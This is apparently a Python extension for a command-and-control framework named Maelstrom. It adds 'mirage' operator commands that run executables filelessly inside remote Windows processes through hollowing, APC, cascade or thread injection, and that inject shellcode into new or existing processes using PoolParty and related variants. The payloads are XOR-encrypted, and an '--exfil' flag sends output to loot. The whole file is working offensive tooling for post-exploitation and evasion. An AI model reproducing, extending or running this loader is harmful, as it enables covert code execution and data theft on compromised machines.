"""Mirage — fileless RunPE & shellcode injection BOF loader for Maelstrom.

Load with:  script load /path/to/mirage/mirage.py   (or in Maelstrom MOP: script load ...)

Commands (inside an x64 agent session):
  mirage run <local.exe> [skeleton.exe] [--tech cascade|apc|thread|hollow] [--timeout SEC] [--map section|va] [--block-dll] [--exfil] [args...]
  mirage spawn <local.bin> [tech] [skel.exe] [--variant 1-8] [--block-dll]
  mirage inject <pid> <local.bin> [tech] [--variant 1-8]

Shellcode techniques: thread (default), ntcreate, apc, cascade (spawn), wth, p3, p3nt
and pool/poolparty (or pool1..pool8 / --variant 1-8 -> PoolParty BOF variant).

Note: the EXE / shellcode paths are read from the OPERATOR machine's filesystem.
"""
import os
import struct

from maelstrom import Demon, RegisterCommand
try:
    from maelstrom import RegisterModule
except ImportError:
    def RegisterModule(*_a, **_k):
        return None

DEFAULT_RUNPE_SKEL = r"C:\Windows\System32\RuntimeBroker.exe"
DEFAULT_POOL_SKEL = r"C:\Windows\System32\notepad.exe"
TECH_WORDS = {
    "thread", "ntcreate", "ntcreatethreadex", "createremotethread", "apc", "earlybird",
    "cascade", "wth", "p3", "p3nt", "p3apc", "pool", "poolparty",
    "pool1", "pool2", "pool3", "pool4", "pool5", "pool6", "pool7", "pool8",
}


def _dist_file(name):
    cands = []
    env_dir = os.environ.get("MIRAGE_DIR")
    if env_dir:
        cands.append(os.path.join(env_dir, "dist", name))
    try:
        here = os.path.dirname(os.path.abspath(__file__))
        cands.append(os.path.join(here, "dist", name))
    except (NameError, TypeError):
        pass
    cands.append(os.path.join(os.getcwd(), "dist", name))
    cands.append(name)
    for p in cands:
        if p and os.path.isfile(p):
            return p
    return cands[0]


def _pstr(s):
    b = s.encode("utf-8", "replace")
    return struct.pack("<I", len(b) + 1) + b + b"\x00"


def _pack_fields(fields):
    return struct.pack("<I", len(fields)) + b"".join(struct.pack("<I", len(f)) + f for f in fields)


def _quote_arg(tok):
    if not tok:
        return '""'
    if " " in tok or "\t" in tok:
        return '"' + tok.replace('"', '\\"') + '"'
    return tok


def _enc_rec(raw):
    key = os.urandom(16)
    enc = bytes(b ^ key[i & 15] for i, b in enumerate(raw))
    return key + enc


def _parse_flags(toks):
    """Return (flags_dict, positionals)."""
    opts = {"tech": None, "timeout": None, "map": "section", "blockdll": False, "exfil": False, "variant": None, "skel": ""}
    pos = []
    i = 0
    while i < len(toks):
        t = toks[i]
        if t == "--block-dll":
            opts["blockdll"] = True; i += 1; continue
        if t == "--exfil":
            opts["exfil"] = True; i += 1; continue
        if t in ("--tech", "--method") and i + 1 < len(toks):
            opts["tech"] = toks[i + 1].lower(); i += 2; continue
        if t.startswith("--tech=") or t.startswith("--method="):
            opts["tech"] = t.split("=", 1)[1].lower(); i += 1; continue
        if t == "--timeout" and i + 1 < len(toks):
            opts["timeout"] = int(toks[i + 1]); i += 2; continue
        if t.startswith("--timeout="):
            opts["timeout"] = int(t.split("=", 1)[1]); i += 1; continue
        if t in ("--map", "--skel", "--skeleton", "--variant", "--pool-variant") and i + 1 < len(toks):
            key = {"--map": "map", "--skel": "skel", "--skeleton": "skel"}.get(t, "variant")
            opts[key] = toks[i + 1]; i += 2; continue
        pos.append(t)
        i += 1
    return opts, pos


def mirage_run(demonID, *param):
    d = Demon(demonID)
    opts, pos = _parse_flags(list(param or []))
    if not pos or pos[0].lower() == "help":
        d.ConsoleWrite(d.CONSOLE_INFO,
            "mirage run <local.exe on operator> [skeleton.exe] [--tech cascade|apc|thread|hollow] [--timeout SEC] [--map section|va] [--block-dll] [--exfil] [args...]")
        return False
    tech = opts["tech"] or "cascade"
    if tech not in ("cascade", "apc", "thread", "hollow"):
        d.ConsoleWrite(d.CONSOLE_ERROR, "mirage run: --tech must be cascade, apc, thread or hollow")
        return False
    pe_path = os.path.expanduser(pos[0])
    if not os.path.isfile(pe_path):
        d.ConsoleWrite(d.CONSOLE_ERROR, "mirage run: file not found on operator: %s" % pe_path)
        return False
    pe = open(pe_path, "rb").read()
    host = DEFAULT_RUNPE_SKEL
    rest_args = []
    for tok in pos[1:]:
        if not rest_args and tok.lower().endswith(".exe") and (":" in tok or "\\" in tok or "/" in tok or tok.lower() in ("notepad.exe", "runtimebroker.exe")):
            host = tok
        else:
            rest_args.append(tok)
    timeout_ms = max(1, min(60, int(opts["timeout"] or 20))) * 1000
    argstr = " ".join(_quote_arg(a) for a in rest_args)
    run_flags = ",".join(f for f, on in (("blockdll", opts["blockdll"]), ("exfil", opts["exfil"])) if on)
    flags = (run_flags + "\x00").encode("latin1")
    fields = [
        host.encode("utf-8") + b"\x00",
        argstr.encode("utf-8") + b"\x00",
        tech.encode("ascii") + b"\x00",
        struct.pack("<I", timeout_ms),
        _enc_rec(pe),
        (opts["map"] or "section").encode("ascii") + b"\x00",
        flags,
    ]
    payload = _pack_fields(fields)
    TaskID = d.ConsoleWrite(d.CONSOLE_TASK, "mirage run %s [%s] -> %s %s" % (os.path.basename(pe_path), tech, os.path.basename(host), argstr))
    return d.InlineExecute(TaskID, "go", _dist_file("runpe.x64.o"), payload, False)


def _run_shellcode(demonID, is_spawn, param):
    d = Demon(demonID)
    opts, pos = _parse_flags(list(param or []))
    pid = 0
    if is_spawn:
        if not pos:
            d.ConsoleWrite(d.CONSOLE_ERROR, "mirage spawn <local.bin> [tech] [skel.exe] [--variant 1-8] [--block-dll]")
            return False
        bin_path = pos[0]
        rest = pos[1:]
    else:
        if len(pos) < 2:
            d.ConsoleWrite(d.CONSOLE_ERROR, "mirage inject <pid> <local.bin> [tech] [--variant 1-8]")
            return False
        try:
            pid = int(pos[0])
        except ValueError:
            d.ConsoleWrite(d.CONSOLE_ERROR, "mirage inject: pid must be integer")
            return False
        bin_path = pos[1]
        rest = pos[2:]

    tech = opts["tech"]
    if tech is None and rest and rest[0].lower() in TECH_WORDS:
        tech = rest.pop(0).lower()
    tech = (tech or "thread").lower()
    skel = opts["skel"] or ""
    if not skel and rest:
        skel = rest[0]

    variant = int(opts["variant"] or 7)
    if tech.startswith("pool") and len(tech) == 5 and tech[4:].isdigit():
        variant = int(tech[4:]); tech = "pool"
    elif tech == "poolparty":
        tech = "pool"

    bin_path = os.path.expanduser(bin_path)
    if not os.path.isfile(bin_path):
        d.ConsoleWrite(d.CONSOLE_ERROR, "mirage: file not found on operator: %s" % bin_path)
        return False
    raw = open(bin_path, "rb").read()

    if tech == "pool":
        if not (1 <= variant <= 8):
            d.ConsoleWrite(d.CONSOLE_ERROR, "mirage pool: --variant must be 1..8")
            return False
        obj = _dist_file("pool_v%d.x64.o" % variant)
    else:
        obj = _dist_file("inject.x64.o")
    if not os.path.isfile(obj):
        d.ConsoleWrite(d.CONSOLE_ERROR, "mirage: missing BOF %s — run make in mirage/" % obj)
        return False

    mode_s = "spawn" if is_spawn else "inject"
    fields = [
        mode_s.encode() + b"\x00",
        tech.encode() + b"\x00",
        skel.encode() + b"\x00",
        struct.pack("<I", pid),
        _enc_rec(raw),
        (b"blockdll\x00" if opts["blockdll"] else b"\x00"),
    ]
    payload = _pack_fields(fields)
    label = "mirage %s %s %s (tech=%s%s)" % (mode_s, os.path.basename(bin_path), pid if not is_spawn else "", tech,
                                            ("/v%d" % variant) if tech == "pool" else "")
    TaskID = d.ConsoleWrite(d.CONSOLE_TASK, label)
    return d.InlineExecute(TaskID, "go", obj, payload, False)


def mirage_spawn(demonID, *param):
    return _run_shellcode(demonID, True, param)


def mirage_inject(demonID, *param):
    return _run_shellcode(demonID, False, param)


RegisterCommand(mirage_run, "mirage", "run", "Run native x64 EXE fileless in RAM with stdout/stderr capture and optional --exfil to loot (--tech cascade|apc|thread|hollow)", 0, "<local.exe> [skeleton.exe] [--tech ...] [--block-dll]", "mirage run /tmp/tool.exe --tech cascade")
RegisterCommand(mirage_spawn, "mirage", "spawn", "Spawn skeleton and execute shellcode filelessly (thread/apc/cascade/p3/p3nt/wth/pool)", 0, "<local.bin> [tech] [skel.exe] [--variant N] [--block-dll]", "mirage spawn /tmp/sc.bin p3 --block-dll")
RegisterCommand(mirage_inject, "mirage", "inject", "Inject shellcode file into existing PID (thread/ntcreate/apc/wth/pool)", 0, "<pid> <local.bin> [tech] [--variant N]", "mirage inject 1234 /tmp/sc.bin wth")
RegisterModule("mirage", "Mirage fileless RunPE + shellcode injection BOFs", "API Only", "mirage run", "mirage run", "")
